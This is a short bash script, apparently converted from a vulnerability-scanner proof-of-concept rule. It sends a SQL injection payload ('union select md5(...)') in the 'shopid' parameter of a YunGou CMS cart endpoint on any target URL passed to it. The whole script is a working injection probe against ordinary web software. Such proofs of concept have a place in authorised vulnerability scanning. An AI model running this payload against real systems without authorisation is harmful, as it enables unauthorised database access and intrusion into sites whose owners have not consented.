#!/bin/bash
# Converted from pocs\yungoucms-sqli.yml

rand=$(( $RANDOM % (2100000000 - 2000000000) + 2000000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/?/member/cart/Fastpay&shopid=-1%20union%20select%20md5($rand),2,3,4%20--+"
